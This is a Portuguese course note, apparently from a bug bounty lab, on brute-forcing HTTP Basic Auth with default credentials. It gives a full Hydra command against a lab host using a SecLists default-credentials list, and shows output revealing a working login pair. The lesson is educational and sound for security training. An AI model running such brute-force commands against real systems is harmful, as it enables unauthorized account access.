---
tipo: curso
notion_id: 1c3b843c69aa8134b7bec0be0e54bfbe
fonte_url: https://app.notion.com/p/1c3b843c69aa8134b7bec0be0e54bfbe
titulo_original: Default Passwords
caminho_original:
- GDS Defence
- Conteúdo
- Cursos
- Cursos
- Bug Bounty Course
- Bug Bounty Hunter Courses Notes
- Login Brute Forcing
- Login Brute Notes
tags_originais:
- Basic HTTP Auth Brute Forcing
ultima_edicao_origem: '2025-03-27T17:41:19.110Z'
tags:
- area/red-team-e-avaliacao-de-seguranca
- tipo/curso
- origem/gds-defence
- tema/autenticacao
- tema/protocolos-de-rede
- estudo/aula
estado_importacao: completa
fonte_exportacao: 99 - Anexos/GDS Defence/Conteúdo/Cursos/Cursos/Bug Bounty Course/Bug Bounty Hunter Courses Notes/Login Brute Forcing/Login Brute Notes/Default Passwords 1c3b843c69aa8134b7bec0be0e54bfbe.md
cobertura_conteudo: completa
responsavel: gds_area_14
revisao_tecnica: pendente
estado_pendencia: em_revisao
pendencias:
- Revisar precisão técnica, atualização e correspondência com a fonte antes do fechamento.
areas_de_origem:
- 06 - Identidade e acesso
papel_estudo: aula
curso: Bug Bounty Course
modulo: Login Brute Forcing
areas_relacionadas:
- area/identidade-e-acesso
---
# Default Passwords

[[14 - Red Team e avaliação de segurança/Cursos/Bug Bounty Course/00 - Curso - Bug Bounty Course#Login Brute Forcing|Bug Bounty Course]]  ·  [[06 - Identidade e acesso/Mapa - Identidade e acesso|Identidade e acesso]]

Tags: Basic HTTP Auth Brute Forcing
Página: 3

### Ataques de Força Bruta com Senhas Padrão

Senhas padrão são frequentemente usadas para contas de usuário para fins de teste. Elas são fáceis de lembrar e também são utilizadas para contas padrão de serviços e aplicações com o objetivo de simplificar o primeiro acesso. Não é incomum que tais contas de usuário sejam negligenciadas ou esquecidas. Devido à tendência natural das pessoas de tornar as coisas mais confortáveis, acabam sendo descuidadas, levando a erros que podem prejudicar a infraestrutura da empresa.

Quando visitamos o site, ele solicitou o formulário de Autenticação HTTP Básica para inserir o nome de usuário e a senha. A Autenticação HTTP Básica geralmente responde com um código de status HTTP 401 Unauthorized. Como mencionamos anteriormente, recorreremos a um ataque de força bruta, pois não temos informações suficientes para tentar outro tipo de ataque, o que abordaremos nesta seção.

### Hydra

O **Hydra** é uma ferramenta útil para Força Bruta de Login, pois cobre uma ampla variedade de ataques e serviços e é relativamente rápida em comparação com outras ferramentas. Ela pode testar qualquer par de credenciais e verificar se são bem-sucedidas ou não, mas de maneira rápida e em grande quantidade.

Se quisermos usá-la em nossa própria máquina, podemos instalar com "apt install hydra -y" ou baixá-la e usá-la a partir do seu repositório no GitHub, mas ela já está pré-instalada no Pwnbox.

Podemos conferir as opções que o hydra fornece e ver suas flags e exemplos de uso:

```
Gabriel D@htb[/htb]$ hydra -h

Sintaxe: hydra [[[-l LOGIN|-L FILE] [-p PASS|-P FILE]] | [-C FILE]] [-e nsr] [-o FILE] [-t TASKS] [-M FILE [-T TASKS]] [-w TIME] [-W TIME] [-f] [-s PORT] [-x MIN:MAX:CHARSET] [-c TIME] [-ISOuvVd46] [-m MODULE_OPT] [service://server[:PORT][/OPT]]

Opções:
<...SNIP...>
  -s PORT   se o serviço estiver em uma porta padrão diferente, defina-a aqui
  -l LOGIN ou -L FILE  login com o nome LOGIN, ou carregue vários logins a partir de FILE
  -p PASS  ou -P FILE  tente a senha PASS, ou carregue várias senhas a partir de FILE
  -u        loop ao redor de usuários, não senhas (efetivo! implícito com -x)
  -f / -F   sair quando um par login/senha for encontrado (-M: -f por host, -F global)
  servidor   o alvo: DNS, IP ou 192.168.0.0/24 (isto OU a opção -M)
  serviço   o serviço a ser quebrado (veja abaixo para protocolos suportados)

<...SNIP...>

Exemplos:
  hydra -l user -P passlist.txt ftp://192.168.0.1
  hydra -L userlist.txt -p defaultpw imap://192.168.0.1/PLAIN
  hydra -C defaults.txt -6 pop3s://[2001:db8::1]:143/TLS:DIGEST-MD5
  hydra -l admin -p password ftp://[192.168.0.0/24]/
  hydra -L logins.txt -P pws.txt -M targets.txt ss
```

### Senhas Padrão

Como não sabemos qual usuário devemos forçar, teremos que forçar ambos os campos. Podemos fornecer listas de palavras diferentes para os nomes de usuário e senhas e iterar sobre todas as combinações possíveis de nomes de usuário e senhas. No entanto, devemos considerar isso como uma última alternativa.

É muito comum encontrar pares de nomes de usuário e senhas usados juntos, especialmente quando as senhas padrão dos serviços não são alteradas. Por isso, é melhor sempre começar com uma lista de pares de credenciais, como `test:test`, e escanear todos eles primeiro.

Isso não deve levar muito tempo, e se não encontrarmos nenhum par funcional, passaremos a usar listas de palavras separadas para cada um ou procuraremos as 100 senhas mais comuns que podem ser usadas.

Podemos encontrar uma lista de pares de login e senha padrão no repositório SecLists, especificamente no diretório `/usr/share/seclists/Passwords/Default-Credentials` dentro do Pwnbox. Neste caso, escolhemos `ftp-betterdefaultpasslist.txt`, pois parece ser o mais relevante para o nosso caso, contendo uma variedade de combinações padrão de usuário/senha. Usaremos as seguintes flags, com base na página de ajuda acima:

| **Opções** | **Descrição** |
| --- | --- |
| -C `ftp-betterdefaultpasslist.txt` | Lista de Credenciais Combinadas |
| `SERVER_IP` | IP do Alvo |
| -s `PORT` | Porta do Alvo |
| `http-get` | Método de Requisição |
| `/` | Caminho do Alvo |

O comando montado resulta em:

```
Gabriel D@htb[/htb]$ hydra -C /usr/share/seclists/Passwords/Default-Credentials/ftp-betterdefaultpasslist.txt 178.211.23.155 -s 31099 http-get /
```

**Hydra v9.1** (c) 2020 por van Hauser/THC & David Maciejak - Por favor, não use em organizações militares ou de serviço secreto, ou para fins ilegais (isso é não vinculativo, estes *** ignoram leis e ética de qualquer maneira).

```
[DATA] max 16 tarefas por 1 servidor, no total 16 tarefas, 66 tentativas de login, ~5 tentativas por tarefa
[DATA] atacando http-get://178.211.23.155:31099/
[31099][http-get] host: 178.211.23.155 login: test senha: testingpw
[STATUS] ataque finalizado para 178.211.23.155 (par válido encontrado)
1 de 1 alvo concluído com sucesso, 1 senha válida encontrada
```

É bastante comum que administradores negligenciem contas e credenciais de teste ou padrão. Por isso, é sempre aconselhável começar escaneando credenciais padrão, pois são frequentemente deixadas inalteradas. Vale até testar manualmente os 3-5 credenciais padrão mais comuns, pois muitas vezes podem ser encontradas em uso.

Podemos visitar o site novamente e tentar o mesmo par para verificar se funciona:

![[99 - Anexos/GDS Defence/attachments/adbae7d0-e073-4a40-b251-a3035548d2b5/Untitled.png]]

Como podemos ver, obtemos acesso e o par realmente funciona. Em seguida, podemos tentar realizar o segundo tipo de varredura usando listas de palavras separadas para nomes de usuário e senhas e ver quanto tempo leva para encontrar o mesmo par que acabamos de identificar.
